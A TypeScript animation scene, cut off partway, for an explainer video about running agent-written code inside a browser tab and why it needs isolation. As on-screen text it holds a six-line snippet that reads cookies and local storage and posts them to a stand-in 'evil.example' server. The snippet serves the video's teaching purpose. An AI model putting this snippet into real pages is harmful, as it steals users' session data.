// The Sandbox, chapter 1: one glass browser tab fills with what a login protects, takes in a stranger's snippet through
// an open door, lights red room by room, and ends grey beside the first wall rising.
import { Camera, CAMERA_HOME, Timeline, ease, voiceTrack } from '../../core';
import type { ChannelRef, SceneState } from '../../core';
import recording from './chapter-1.voice.json';
import {
  CastDefs,
  CookieIcon,
  DbIcon,
  DIM,
  GREY,
  INK,
  Agent,
  Motes,
  RequestIcon,
  SNIP,
  SNIP_LIT,
  Snippet,
  StorageIcon,
  TAB_BAR,
  TAB_LIT,
  TAB_TEXT,
  Tab,
  Tag,
  Txt,
  WALL,
  Wall,
  Glow,
  clamp,
  lerp,
  mixHex,
  smooth,
  snippetH,
} from './cast';

const voice = voiceTrack(recording);

// ---------------------------------------------------------------------------
// Geometry, worked out once
// ---------------------------------------------------------------------------
const TAB_R = 1220; // the tab's right edge never moves
const TAB_T = 80;
const TAB_B = 560;
const WIDE_L = 320; // the tab's left edge when it is wide
const NARROW_L = 645; // ... when the snippet card needs the left of the stage

const CODE = [
  '// an agent-authored snippet — looks harmless',
  'const t = document.cookie;',
  'const s = JSON.stringify(localStorage);',
  "fetch('https://evil.example/collect', {",
  "  method: 'POST',",
  '  body: t + s });',
];
const BIG = { x: 40, y: 130, w: 575, size: 20 };
const BIG_H = snippetH(CODE.length, BIG.size);
const SMALL_W = 150;
const SMALL_SIZE = 13;
const SMALL_H = snippetH(CODE.length, SMALL_SIZE);
const WAIT = { x: 100, y: 322 }; // the compact card, outside the door
const INSIDE = { x: 340, y: 300 }; // just through the door
const HOME = { x: 405, y: 291 }; // where it settles in the page
const SNIP_C = { x: HOME.x + SMALL_W / 2, y: HOME.y + SMALL_H / 2 };
const DOOR = { x: WIDE_L, y0: 282, y1: 440 };

interface Room {
  cx: number;
  cy: number;
  name: string[];
  lit: string[];
}
const ROOMS: Room[] = [
  { cx: 790, cy: 232, name: ['cookies', 'HttpOnly: hidden'], lit: ['cookies scripts can see', 'HttpOnly: hidden'] },
  { cx: 790, cy: 420, name: ['local storage'], lit: ['local storage'] },
  { cx: 1070, cy: 232, name: ['cached database'], lit: ['cached database', 'within reach'] },
  { cx: 1070, cy: 420, name: ['requests as you,', 'to your own server'], lit: ['requests as you,', 'to your own server'] },
];
/** the order the rooms light in line 4: cookies, storage, database, (the page), requests */
const LIGHT_AT = [0, 1, 2, 4];
const PAGE_AT = 3;

// The page itself: a few element blocks in the tab's left column.
const DOM = [
  { x: 345, y: 146, w: 250, h: 26 },
  { x: 345, y: 186, w: 118, h: 14 },
  { x: 475, y: 186, w: 120, h: 14 },
  { x: 345, y: 456, w: 250, h: 14 },
  { x: 345, y: 482, w: 170, h: 14 },
  { x: 345, y: 516, w: 250, h: 22 },
];

// After the last line the whole tab shrinks to the left to make room for the wall.
const SHRINK = { s: 0.78, x0: WIDE_L, y0: TAB_T, x1: 70, y1: 120 };
const WALL_X = 880;

// ---------------------------------------------------------------------------
// Timeline
// ---------------------------------------------------------------------------
function buildScene() {
  const tl = new Timeline();
  voice.captions(tl);
  const D = voice.duration;
  const cam = tl.channel('cam', CAMERA_HOME);
  const drift = tl.channel('drift', 0);
  tl.tween(drift, D, { at: 0, dur: D, ease: ease.linear });

  // line 0: the tab, the agent's code, almostnode
  const tabIn = tl.channel('tabIn', 0);
  tl.tween(tabIn, 1, { at: 0, dur: 0.5, ease: ease.enter });
  const agentIn = tl.channel('agentIn', 0);
  tl.tween(agentIn, 1, { at: 0.15, dur: 0.6, ease: ease.enter });
  tl.tween(agentIn, 0, { at: voice.at(1), dur: 0.6, ease: ease.move });
  const arm = tl.channel('arm', 0);
  tl.tween(arm, 1, { at: voice.on(0, 'write code'), dur: 0.9, ease: ease.linear });
  const cardType = tl.channel('cardType', 0);
  tl.tween(cardType, 1, { at: voice.on(0, 'write code'), dur: 0.8, ease: ease.enter });
  const cardMove = tl.channel('cardMove', 0);
  tl.tween(cardMove, 1, { at: voice.on(0, 'then run it') - 0.05, dur: 1.1, ease: ease.move });
  const cardRed = tl.channel('cardRed', 0);
  tl.tween(cardRed, 1, { at: voice.on(0, 'running code you did not') - 0.05, dur: 0.5, ease: ease.enter });
  const cardOut = tl.channel('cardOut', 0);
  tl.tween(cardOut, 1, { at: voice.at(1), dur: 0.6, ease: ease.move });
  const titleTab = tl.channel('titleTab', 0);
  tl.tween(titleTab, 1, { at: voice.on(0, 'one browser tab'), dur: 0.5, ease: ease.enter });
  tl.tween(titleTab, 0, { at: voice.on(1, 'your page') - 0.4, dur: 0.35, ease: ease.move });
  const hexIn = tl.channel('hexIn', 0);
  tl.tween(hexIn, 1, { at: voice.on(0, 'whole node runtime'), dur: 1.0, ease: ease.pop });
  const hexLabel = tl.channel('hexLabel', 0);
  tl.tween(hexLabel, 1, { at: voice.on(0, 'almostnode'), dur: 0.5, ease: ease.enter });
  const hexDock = tl.channel('hexDock', 0);
  tl.tween(hexDock, 1, { at: voice.at(1), dur: 0.9, ease: ease.move });
  const tabGlow = tl.channel('tabGlow', 0);
  tl.tween(tabGlow, 1, { at: voice.on(0, 'inside one browser tab'), dur: 0.5, ease: ease.enter });
  tl.tween(tabGlow, 0, { at: voice.on(0, 'inside one browser tab') + 1.6, dur: 1.2, ease: ease.move });

  // line 1: your page and what it holds
  const titlePage = tl.channel('titlePage', 0);
  tl.tween(titlePage, 1, { at: voice.on(1, 'your page'), dur: 0.5, ease: ease.enter });
  const page = tl.channel('page', 0);
  tl.tween(page, 1, { at: voice.on(1, 'not empty'), dur: 1.0, ease: ease.enter });
  tl.tween(page, 0, { at: voice.at(2), dur: 0.5, ease: ease.move });
  tl.tween(page, 1, { at: voice.at(3) + 0.6, dur: 0.8, ease: ease.enter });
  const rooms = tl.channel('rooms', 0);
  tl.tween(rooms, 1, { at: voice.on(1, 'cookies') - 0.05, dur: 0.55, ease: ease.pop });
  tl.tween(rooms, 2, { at: voice.on(1, 'local storage') - 0.05, dur: 0.55, ease: ease.pop });
  tl.tween(rooms, 3, { at: voice.on(1, 'cached database') - 0.05, dur: 0.55, ease: ease.pop });
  tl.tween(rooms, 4, { at: voice.on(1, 'power to make requests') - 0.05, dur: 0.55, ease: ease.pop });
  const bracket = tl.channel('bracket', 0);
  tl.tween(bracket, 1, { at: voice.on(1, 'Much of what a login protects'), dur: 1.1, ease: ease.draw });
  tl.tween(bracket, 0, { at: voice.at(2), dur: 0.5, ease: ease.move });

  // line 2: the snippet, typed out
  const tabL = tl.channel('tabL', WIDE_L);
  tl.tween(tabL, NARROW_L, { at: voice.at(2), dur: 1.0, ease: ease.move });
  tl.tween(tabL, WIDE_L, { at: voice.at(3), dur: 1.2, ease: ease.move });
  const snipIn = tl.channel('snipIn', 0);
  tl.tween(snipIn, 1, { at: voice.on(2, 'hands you this'), dur: 0.8, ease: ease.move });
  const snipType = tl.channel('snipType', 0);
  tl.tween(snipType, 1, { at: voice.on(2, 'Six lines'), dur: 2.2, ease: ease.linear });
  const litStep = tl.channel('litStep', 0);
  tl.tween(litStep, 1, { at: voice.on(2, 'grab the cookie') - 0.05, dur: 0.35, ease: ease.enter });
  tl.tween(litStep, 2, { at: voice.on(2, 'serialize local storage') - 0.05, dur: 0.35, ease: ease.enter });
  tl.tween(litStep, 3, { at: voice.on(2, 'post it to a server') - 0.05, dur: 0.35, ease: ease.enter });
  tl.tween(litStep, 4, { at: voice.at(3), dur: 0.5, ease: ease.move });
  const server = tl.channel('server', 0);
  tl.tween(server, 1, { at: voice.on(2, 'post it to a server'), dur: 0.7, ease: ease.enter });
  tl.tween(server, 0, { at: voice.at(3), dur: 0.5, ease: ease.move });
  const stamp = tl.channel('stamp', 0);
  tl.tween(stamp, 1, { at: voice.on(2, 'ordinary browser calls') - 0.1, dur: 0.45, ease: ease.pop });
  // the rooms' names step back while the snippet is read; each returns when its room lights in line 4
  const roomNames = tl.channel('roomNames', 1);
  tl.tween(roomNames, 0, { at: voice.on(2, 'Six lines'), dur: 0.5, ease: ease.move });
  tl.tween(stamp, 0, { at: voice.at(3), dur: 0.4, ease: ease.move });

  // line 3: the open door
  const small = tl.channel('small', 0);
  tl.tween(small, 1, { at: voice.at(3) + 0.1, dur: 1.2, ease: ease.move });
  const door = tl.channel('door', 0);
  tl.tween(door, 1, { at: voice.on(3, 'call execute') - 0.1, dur: 0.6, ease: ease.enter });
  const pass = tl.channel('pass', 0);
  tl.tween(pass, 1, { at: voice.on(3, 'runs immediately') - 0.1, dur: 1.0, ease: ease.move });
  const noSetup = tl.channel('noSetup', 0);
  tl.tween(noSetup, 1, { at: voice.on(3, 'no setup'), dur: 0.5, ease: ease.enter });
  tl.tween(noSetup, 0, { at: voice.at(5), dur: 0.5, ease: ease.move });
  const land = tl.channel('land', 0);
  tl.tween(land, 1, { at: voice.on(3, 'main thread') - 0.05, dur: 0.8, ease: ease.move });
  const mainLabel = tl.channel('mainLabel', 0);
  tl.tween(mainLabel, 1, { at: voice.on(3, 'main thread'), dur: 0.5, ease: ease.enter });
  tl.tween(mainLabel, 0, { at: voice.at(4), dur: 0.5, ease: ease.move });
  const watch = tl.channel('watch', 0);
  tl.tween(watch, 1, { at: voice.on(3, 'Watch'), dur: 0.8, ease: ease.enter });

  // line 4: the rooms light red
  const reach = tl.channel('reach', 0);
  tl.tween(reach, 1, { at: voice.on(4, 'the cookies scripts') - 0.05, dur: 0.5, ease: ease.enter });
  tl.tween(reach, 2, { at: voice.on(4, 'storage') - 0.05, dur: 0.5, ease: ease.enter });
  tl.tween(reach, 3, { at: voice.on(4, 'the database') - 0.05, dur: 0.5, ease: ease.enter });
  tl.tween(reach, 4, { at: voice.on(4, 'the page') - 0.05, dur: 0.5, ease: ease.enter });
  tl.tween(reach, 5, { at: voice.on(4, 'requests to your own server') - 0.05, dur: 0.5, ease: ease.enter });
  // the snippet's body (readable cookies + storage) rides out to the stranger, line 2
  const leak = tl.channel('leak', 0);
  tl.tween(leak, 1, { at: voice.on(2, 'post it to a server') + 0.3, dur: 2.2, ease: ease.move });
  const borderRed = tl.channel('borderRed', 0);
  tl.tween(borderRed, 1, { at: voice.on(4, 'already inside') - 0.05, dur: 0.6, ease: ease.enter });
  const pageLabel = tl.channel('pageLabel', 0);
  tl.tween(pageLabel, 1, { at: voice.on(4, 'the page') - 0.05, dur: 0.5, ease: ease.enter });

  // line 5: the README plaque
  const plaque = tl.channel('plaque', 0);
  tl.tween(plaque, 1, { at: voice.on(5, 'read-me') - 0.05, dur: 0.5, ease: ease.pop });
  const plaqueOut = tl.channel('plaqueOut', 0);
  tl.tween(plaqueOut, 1, { at: voice.at(6), dur: 0.9, ease: ease.move });
  const ul1 = tl.channel('ul1', 0);
  tl.tween(ul1, 1, { at: voice.on(5, 'Do not use'), dur: 1.2, ease: ease.draw });
  const plq2 = tl.channel('plq2', 0);
  tl.tween(plq2, 1, { at: voice.on(5, 'main thread') - 0.1, dur: 0.5, ease: ease.enter });
  const ul2 = tl.channel('ul2', 0);
  tl.tween(ul2, 1, { at: voice.on(5, 'full access'), dur: 1.0, ease: ease.draw });
  const danger = tl.channel('danger', 0);
  tl.tween(danger, 1, { at: voice.on(5, 'documented as the dangerous'), dur: 0.5, ease: ease.pop });

  // line 6: their interests, your authority, subtracted
  const their = tl.channel('their', 0);
  tl.tween(their, 1, { at: voice.on(6, 'interests'), dur: 0.5, ease: ease.enter });
  const authority = tl.channel('authority', 0);
  tl.tween(authority, 1, { at: voice.on(6, 'running with your authority'), dur: 0.9, ease: ease.draw });
  const subtract = tl.channel('subtract', 0);
  tl.tween(subtract, 5, { at: voice.on(6, 'subtracting') - 0.05, dur: 1.6, ease: ease.linear });
  const isoLabel = tl.channel('isoLabel', 0);
  tl.tween(isoLabel, 1, { at: voice.on(6, 'subtracting') - 0.05, dur: 0.6, ease: ease.move });

  // line 7: the tab goes grey and the wall rises
  const endFade = tl.channel('endFade', 0);
  tl.tween(endFade, 1, { at: voice.at(6), dur: 0.6, ease: ease.move });
  const l6Fade = tl.channel('l6Fade', 0);
  tl.tween(l6Fade, 1, { at: voice.at(7), dur: 0.6, ease: ease.move });
  const grey = tl.channel('grey', 0);
  tl.tween(grey, 1, { at: voice.at(7), dur: 1.2, ease: ease.move });
  const shrink = tl.channel('shrink', 0);
  tl.tween(shrink, 1, { at: voice.at(6) + 0.1, dur: 1.3, ease: ease.move });
  const wall = tl.channel('wall', 0);
  tl.tween(wall, 1, { at: voice.on(7, 'removes the authority') - 0.1, dur: 1.8, ease: ease.draw });
  const wallLabel = tl.channel('wallLabel', 0);
  tl.tween(wallLabel, 1, { at: voice.on(7, 'same-origin policy') - 0.05, dur: 0.6, ease: ease.enter });
  const next = tl.channel('next', 0);
  tl.tween(next, 1, { at: voice.on(7, 'That is next'), dur: 0.5, ease: ease.enter });

  return {
    tl, cam, drift, tabIn, agentIn, arm, cardType, cardMove, cardRed, cardOut, titleTab, hexIn, hexLabel, hexDock, tabGlow,
    titlePage, page, rooms, bracket, tabL, snipIn, snipType, litStep, server, stamp, small, door, pass, noSetup, land,
    mainLabel, watch, reach, borderRed, pageLabel, plaque, plaqueOut, ul1, ul2, plq2, danger, their, authority, subtract, isoLabel,
    endFade, l6Fade, grey, shrink, wall, wallLabel, next, leak, roomNames,
  };
}
const scene = buildScene();

// ---------------------------------------------------------------------------
// Pieces
// ---------------------------------------------------------------------------
function Hexagon({ cx, cy, r, spin, opacity }: { cx: number; cy: number; r: number; spin: number; opacity: number }) {
  if (opacity <= 0.01 || r < 1) return null;
  const pts = (rr: number, off: number) =>
    Array.from({ length: 6 }, (_, i) => {
      const a = off + (i / 6) * Math.PI * 2 - Math.PI / 2;
      return `${cx + Math.cos(a) * rr},${cy + Math.sin(a) * rr}`;
    }).join(' ');
  return (
    <g opacity={opacity}>
      <Glow x={cx} y={cy} r={r * 1.9} color={TAB_LIT} />
      <polygon points={pts(r, 0)} fill="#2a1023" stroke={TAB_LIT} strokeWidth={Math.max(2, r * 0.06)} strokeLinejoin="round" />
      <polygon points={pts(r * 0.72, spin)} fill="none" stroke={TAB_TEXT} strokeOpacity={0.55} strokeWidth={Math.max(1.5, r * 0.03)} strokeDasharray={`${r * 0.18} ${r * 0.1}`} />
      {r > 30 && (
        <text x={cx} y={cy + r * 0.2} fontSize={r * 0.55} fontFamily="ui-monospace, Menlo, monospace" fontWeight={700} fill={TAB_TEXT} textAnchor="middle">
          {'{ }'}
        </text>
      )}
    </g>
  );
}

function RoomIcon({ i, cx, cy, s, color }: { i: number; cx: number; cy: number; s: number; color?: string }) {
  if (i === 0) return <CookieIcon cx={cx} cy={cy} s={s} color={color} />;
  if (i === 1) return <StorageIcon cx={cx} cy={cy} s={s * 1.05} color={color ?? '#c9a6ff'} />;
  if (i === 2) return <DbIcon cx={cx} cy={cy} s={s * 0.8} color={color} />;
  return <RequestIcon cx={cx} cy={cy} s={s * 1.05} color={color ?? '#8fd3ff'} />;
}

/** a lidded jar: the HttpOnly cookies, which scripts cannot open. It never lights. */
function HttpOnlyJar({ cx, cy, grey }: { cx: number; cy: number; grey: number }) {
  const rim = mixHex('#b98aa8', '#5d6472', grey);
  return (
    <g>
      <rect x={cx - 27} y={cy - 22} width={54} height={60} rx={12} fill="#1b1420" stroke={rim} strokeWidth={2.5} />
      <CookieIcon cx={cx} cy={cy + 10} s={34} opacity={0.45 * (1 - grey * 0.5)} />
      <rect x={cx - 33} y={cy - 36} width={66} height={16} rx={5} fill={mixHex('#6e4a63', '#3c414c', grey)} stroke={rim} strokeWidth={2} />
      <rect x={cx - 7} y={cy - 33} width={14} height={10} rx={2} fill="#1b1420" />
      <rect x={cx - 22} y={cy - 18} width={6} height={44} rx={3} fill="#ffffff" opacity={0.08} />
    </g>
  );
}

/** your own server, beside the requests room: requests go there as you */
function OwnServer({ x, y, lit, grey, flow }: { x: number; y: number; lit: number; grey: number; flow: number }) {
  const c = grey > 0.5 ? GREY : mixHex('#8fd3ff', SNIP_LIT, lit);
  return (
    <g>
      {[0, 1, 2].map((k) => (
        <g key={k}>
          <rect x={x - 20} y={y + k * 15} width={40} height={12} rx={3} fill="#162030" stroke={c} strokeWidth={2} />
          <circle cx={x + 12} cy={y + 6 + k * 15} r={2.4} fill={c} />
        </g>
      ))}
      {lit > 0.02 && (
        <path
          d={`M ${x - 62} ${y + 40} Q ${x - 40} ${y + 30} ${x - 24} ${y + 22}`}
          fill="none"
          stroke={c}
          strokeWidth={3}
          strokeDasharray="6 6"
          strokeDashoffset={-flow * 24}
          opacity={lit}
        />
      )}
    </g>
  );
}

/** a thread from the snippet to a room, with dashes flowing outward */
function Thread({ x1, y1, x2, y2, bend, u, flow, color }: { x1: number; y1: number; x2: number; y2: number; bend: number; u: number; flow: number; color: string }) {
  if (u <= 0.01) return null;
  const mx = (x1 + x2) / 2;
  const my = (y1 + y2) / 2 + bend;
  const d = `M ${x1} ${y1} Q ${mx} ${my} ${x2} ${y2}`;
  const len = Math.hypot(x2 - x1, y2 - y1) * 1.15;
  return (
    <g>
      <path d={d} fill="none" stroke={color} strokeWidth={8} opacity={0.12 * u} />
      <path d={d} fill="none" stroke={color} strokeWidth={3} strokeDasharray={`${len}`} strokeDashoffset={len * (1 - u)} opacity={0.75} />
      {u > 0.98 && <path d={d} fill="none" stroke="#ffd0d0" strokeWidth={3} strokeDasharray="6 22" strokeDashoffset={-flow * 40} opacity={0.6} />}
    </g>
  );
}

// ---------------------------------------------------------------------------
// Render
// ---------------------------------------------------------------------------
export function Render({ s }: { s: SceneState }) {
  const n = (c: ChannelRef<number>): number => s.get(c);
  const drift = n(scene.drift);
  const tabIn = n(scene.tabIn);
  const tabL = n(scene.tabL);
  const borderRed = n(scene.borderRed);
  const grey = n(scene.grey);
  const shrink = n(scene.shrink);
  const endFade = n(scene.endFade);
  const reach = n(scene.reach);
  const subtract = n(scene.subtract);
  const roomsN = n(scene.rooms);
  const page = n(scene.page);
  const small = n(scene.small);
  const pass = n(scene.pass);
  const land = n(scene.land);
  const cardMove = n(scene.cardMove);
  const cardOut = n(scene.cardOut);
  const cardRed = n(scene.cardRed);
  const snipIn = n(scene.snipIn);
  const plaque = n(scene.plaque);
  const plaqueOut = n(scene.plaqueOut);
  const authority = n(scene.authority);
  const isoLabel = n(scene.isoLabel);
  const l6Fade = n(scene.l6Fade);
  const shX = (x: number) => SHRINK.x1 + (x - SHRINK.x0) * SHRINK.s;
  const shY = (y: number) => SHRINK.y1 + (y - SHRINK.y0) * SHRINK.s;

  const sheen = ((drift % 9) / 9) * 1.0;
  const border = mixHex(mixHex(TAB_LIT, SNIP_LIT, borderRed), '#5d6472', grey);
  const pageRed = clamp(reach - PAGE_AT) * (1 - clamp(subtract - 4));

  // the tab and everything in it shrinks to the left at the end
  const sk = smooth(shrink);
  const sc = lerp(1, SHRINK.s, sk);
  const tx = lerp(0, SHRINK.x1 - SHRINK.x0 * SHRINK.s, sk);
  const ty = lerp(0, SHRINK.y1 - SHRINK.y0 * SHRINK.s, sk);

  // the agent's card (line 0): from the agent's side into the page
  const cm = smooth(cardMove);
  const agentCard = {
    x: lerp(WAIT.x, HOME.x, cm),
    y: lerp(WAIT.y, HOME.y, cm) - 60 * Math.sin(cm * Math.PI),
  };

  // the stranger's snippet (lines 2 to 7): big card → compact at the door → through it → home
  const bigOn = snipIn > 0.001;
  const sm = smooth(small);
  const pa = smooth(pass);
  const la = smooth(land);
  const compact = {
    x: lerp(lerp(WAIT.x, INSIDE.x, pa), HOME.x, la),
    y: lerp(lerp(WAIT.y, INSIDE.y, pa), HOME.y, la) - 26 * Math.sin(la * Math.PI),
  };
  const box = {
    x: lerp(BIG.x - (1 - smooth(snipIn)) * 700, compact.x, sm),
    y: lerp(BIG.y, compact.y, sm),
    w: lerp(BIG.w, SMALL_W, sm),
  };
  const crossK = smooth((sm - 0.25) / 0.5);
  const litStep = n(scene.litStep);
  const lineLit = (i: number) => {
    const step = i === 1 ? 1 : i === 2 ? 2 : i >= 3 ? 3 : 99;
    const u = clamp(litStep - step + 1);
    const after = clamp(litStep - step);
    const fade = clamp(litStep - 3);
    return u * (1 - after * 0.5) * (1 - fade);
  };
  const lits = CODE.map((_, i) => lineLit(i));
  const bob = Math.sin(drift * 1.3) * 3;
  const watch = n(scene.watch);

  // labels of rooms crossfade when they light
  const roomLit = (i: number) => clamp(reach - LIGHT_AT[i]) * (1 - clamp(subtract - i));
  const roomGrey = (i: number) => clamp(subtract - i);

  const hexIn = n(scene.hexIn);
  const hexDock = smooth(n(scene.hexDock));
  const hex = {
    x: lerp(930, TAB_R - 40, hexDock),
    y: lerp(300, TAB_T + TAB_BAR / 2, hexDock),
    r: lerp(88, 13, hexDock) * clamp(hexIn, 0, 1.2),
  };

  const plq = smooth(plaqueOut);
  const plaqueX = 925 + plq * 420;
  const plaqueCover = clamp(plaque * 3) * (1 - plq);

  return (
    <Camera {...s.get(scene.cam)}>
      <CastDefs />
      <Motes t={drift} n={36} seed={1} color={TAB_TEXT} opacity={0.7} />

      <g transform={`translate(${tx} ${ty}) scale(${sc})`}>
        <Tab
          id="ch1-tab"
          x={tabL}
          y={TAB_T}
          w={TAB_R - tabL}
          h={TAB_B - TAB_T}
          border={border}
          glow={n(scene.tabGlow) + borderRed * (1 - grey) * 0.8}
          glowColor={borderRed > 0.5 ? SNIP_LIT : TAB_LIT}
          sheen={sheen}
          grey={grey}
          opacity={tabIn}
        >
          {/* the title: 'one browser tab', then 'your page' */}
          <Txt x={tabL + 104} y={TAB_T + TAB_BAR / 2 + 9} size={26} anchor="start" opacity={n(scene.titleTab)}>
            one browser tab
          </Txt>
          <Txt x={tabL + 104} y={TAB_T + TAB_BAR / 2 + 9} size={26} anchor="start" color={grey > 0.5 ? '#aab1bd' : INK} opacity={n(scene.titlePage)}>
            your page
          </Txt>
        </Tab>

        {/* the page itself: a few element blocks in the left column */}
        {page > 0.01 && (
          <g opacity={page * (1 - grey * 0.4)}>
            {DOM.map((b, i) => {
              const u = clamp(page * (DOM.length + 2) - i, 0, 1) * (tabL < 400 ? 1 : 0);
              const c = mixHex('#6b5a6a', SNIP_LIT, pageRed);
              return <rect key={i} x={b.x} y={b.y} width={b.w * u} height={b.h} rx={5} fill={c} opacity={0.45 + pageRed * 0.4} />;
            })}
          </g>
        )}
        {pageRed > 0.01 && <rect x={WIDE_L + 12} y={TAB_T + TAB_BAR + 8} width={300} height={TAB_B - TAB_T - TAB_BAR - 20} rx={14} fill={SNIP_LIT} opacity={0.07 * pageRed} />}
        <Txt x={480} y={240} size={32} color={SNIP_LIT} opacity={n(scene.pageLabel) * (1 - grey)}>
          the page
        </Txt>
        <Txt x={480} y={272} size={26} color={INK} weight={500} opacity={n(scene.pageLabel) * (1 - grey)}>
          DOM = its elements
        </Txt>

        {/* the rooms */}
        {ROOMS.map((r, i) => {
          const a = clamp(roomsN - i, 0, 1.15);
          if (a <= 0.01) return null;
          const lit = roomLit(i);
          const gr = Math.max(roomGrey(i), grey);
          const scale = 0.6 + 0.4 * Math.min(a, 1.1);
          const stroke = mixHex(mixHex('#8a4f7a', SNIP_LIT, lit), '#4b505c', gr);
          const relabel = clamp(reach - LIGHT_AT[i]) > 0.5 && r.lit.join() !== r.name.join();
          const lines = relabel ? r.lit : r.name;
          const labelColor = gr > 0.5 ? '#9aa1ad' : lit > 0.5 ? '#ffd2d2' : INK;
          return (
            <g key={i} opacity={Math.min(1, a)} transform={`translate(${r.cx} ${r.cy}) scale(${scale}) translate(${-r.cx} ${-r.cy})`}>
              <Glow x={r.cx} y={r.cy - 30} r={lerp(110, 140, lit)} color={lit > 0.02 ? SNIP_LIT : gr > 0.5 ? GREY : TAB_TEXT} opacity={0.55 + lit * 0.9 - gr * 0.3} />
              <ellipse cx={r.cx} cy={r.cy + 14} rx={70} ry={13} fill="#000" opacity={0.35} />
              <ellipse cx={r.cx} cy={r.cy + 12} rx={74} ry={14} fill="none" stroke={stroke} strokeWidth={2 + lit * 2} opacity={0.9} />
              <g opacity={1 - gr * 0.55} transform={`translate(0 ${Math.sin(drift * 1.1 + i * 1.7) * 3})`}>
                {i === 0 ? (
                  <>
                    <RoomIcon i={0} cx={r.cx - 46} cy={r.cy - 34} s={74} color={gr > 0.5 ? GREY : lit > 0.5 ? SNIP_LIT : undefined} />
                    <HttpOnlyJar cx={r.cx + 50} cy={r.cy - 34} grey={gr} />
                  </>
                ) : (
                  <RoomIcon i={i} cx={r.cx} cy={r.cy - 34} s={84} color={gr > 0.5 ? GREY : lit > 0.5 ? SNIP_LIT : undefined} />
                )}
                {i === 3 && <OwnServer x={r.cx + 92} y={r.cy - 60} lit={lit} grey={gr} flow={drift} />}
              </g>
              <g opacity={(1 - plaqueCover) * Math.max(n(scene.roomNames), clamp((reach - LIGHT_AT[i]) * 2))}>
                {lines.map((t, k) => {
                  const aside = k === 1 && (i === 0 || i === 2);
                  return (
                    <Txt
                      key={t}
                      x={r.cx - (i === 0 ? 22 : 0)}
                      y={r.cy + (lines.length === 1 ? 62 : 54 + k * 30)}
                      size={lines.length === 1 ? 28 : aside ? 22 : t.length > 18 ? 24 : 26}
                      color={aside ? (gr > 0.5 ? '#9aa1ad' : '#d9c6d2') : labelColor}
                      weight={aside ? 500 : 600}
                    >
                      {t}
                    </Txt>
                  );
                })}
              </g>
            </g>
          );
        })}

        {/* everything a login protects */}
        {n(scene.bracket) > 0.01 && (
          <rect
            x={652}
            y={132}
            width={556}
            height={388}
            rx={22}
            fill="none"
            stroke={TAB_TEXT}
            strokeWidth={4}
            strokeDasharray={`${1900 * n(scene.bracket)} 3000`}
            opacity={Math.min(1, n(scene.bracket) * 1.5)}
          />
        )}

        {/* threads from the snippet to every room it can reach */}
        {ROOMS.map((r, i) => (
          <Thread
            key={i}
            x1={SNIP_C.x + 72}
            y1={SNIP_C.y + [-40, 10, -60, 40][i]}
            x2={r.cx - 50}
            y2={r.cy - 34}
            bend={[-30, 10, -150, 110][i]}
            u={roomLit(i) * (1 - plaqueCover)}
            flow={drift}
            color={SNIP_LIT}
          />
        ))}

        {/* the agent's card, line 0 */}
        {cardOut < 0.99 && n(scene.cardType) > 0.01 && (
          <g opacity={1 - cardOut} transform={`translate(${agentCard.x + SMALL_W / 2} ${agentCard.y + SMALL_H / 2}) scale(${1 - cardOut * 0.4}) translate(${-agentCard.x - SMALL_W / 2} ${-agentCard.y - SMALL_H / 2})`}>
            <Snippet
              x={agentCard.x}
              y={agentCard.y}
              w={SMALL_W}
              lines={CODE}
              size={SMALL_SIZE}
              bars
              shown={n(scene.cardType)}
              border={mixHex('#c7d2e3', SNIP, cardRed)}
              glow={cardRed}
            />
            <Txt x={agentCard.x + SMALL_W / 2} y={agentCard.y - 20} size={26} color={SNIP_LIT} opacity={cardRed}>
              code you did not write
            </Txt>
          </g>
        )}

        {/* the stranger's snippet, lines 2 on */}
        {bigOn && (
          <g transform={`translate(0 ${sm > 0.99 ? bob * watch : 0})`}>
            {crossK < 0.99 && (
              <g opacity={1 - crossK} transform={`translate(${box.x} ${box.y}) scale(${box.w / BIG.w})`}>
                <Snippet x={0} y={0} w={BIG.w} lines={CODE} size={BIG.size} shown={n(scene.snipType)} lit={lits} />
              </g>
            )}
            {crossK > 0.01 && (
              <g opacity={crossK} transform={`translate(${box.x} ${box.y}) scale(${box.w / SMALL_W})`}>
                <Snippet x={0} y={0} w={SMALL_W} lines={CODE} size={SMALL_SIZE} bars glow={Math.max(watch * (0.6 + 0.4 * Math.sin(drift * 3)), borderRed) * (1 - grey * 0.5)} />
              </g>
            )}
          </g>
        )}
      </g>

      {/* the agent, line 0 */}
      <g opacity={n(scene.agentIn)}>
        <Agent cx={175} cy={232} s={92} arm={Math.sin(n(scene.arm) * Math.PI * 6) * 0.5} />
        <Txt x={175} y={120} size={28}>
          agent writes code
        </Txt>
      </g>

      {/* almostnode, docked into the tab's corner at line 1 */}
      <Hexagon cx={hex.x} cy={hex.y} r={hex.r} spin={drift * 0.25} opacity={Math.min(1, hexIn) * tabIn * (1 - grey * 0.6) * (1 - sk)} />
      <g opacity={n(scene.hexLabel) * (1 - hexDock)}>
        <Txt x={930} y={438} size={36} color={TAB_TEXT} weight={700}>
          almostnode
        </Txt>
        <Txt x={930} y={476} size={24} color={INK} weight={500}>
          Node-compatible, in the browser
        </Txt>
      </g>

      {/* line 2: a stranger's server, and the stamp */}
      {n(scene.server) > 0.01 && (
        <g opacity={n(scene.server)}>
          <path
            d={`M ${BIG.x + 545} ${BIG.y + BIG_H - 60} C ${BIG.x + 640} ${BIG.y + BIG_H + 40}, ${BIG.x + 560} ${BIG.y + BIG_H + 95}, 168 ${BIG.y + BIG_H + 85}`}
            fill="none"
            stroke={SNIP_LIT}
            strokeWidth={3}
            strokeDasharray="8 8"
            strokeDashoffset={-drift * 30}
          />
          <g transform={`translate(110 ${BIG.y + BIG_H + 105})`}>
            {[0, 1, 2].map((k) => (
              <g key={k}>
                <rect x={-44} y={-34 + k * 23} width={88} height={19} rx={4} fill="#2a1416" stroke={SNIP_LIT} strokeWidth={2} />
                <circle cx={30} cy={-24.5 + k * 23} r={3.5} fill={SNIP_LIT} opacity={0.5 + 0.5 * Math.sin(drift * 6 + k)} />
              </g>
            ))}
          </g>
          <Txt x={178} y={BIG.y + BIG_H + 105} size={28} anchor="start" color={INK}>
            a stranger's server
          </Txt>
          <Tag x={178} y={BIG.y + BIG_H + 139} text="made-up name" anchor="start" />
          {/* what leaves is the body: the cookies a script can read, and the storage */}
          {[0, 1].map((k) => {
            const u = clamp(n(scene.leak) * 1.15 - k * 0.15);
            const op = clamp(u * 8) * (1 - clamp((u - 0.88) / 0.12));
            if (op <= 0.01) return null;
            const [px, py] = LEAK_AT(smooth(u));
            return k === 0 ? (
              <CookieIcon key={k} cx={px} cy={py - 22} s={40} opacity={op} />
            ) : (
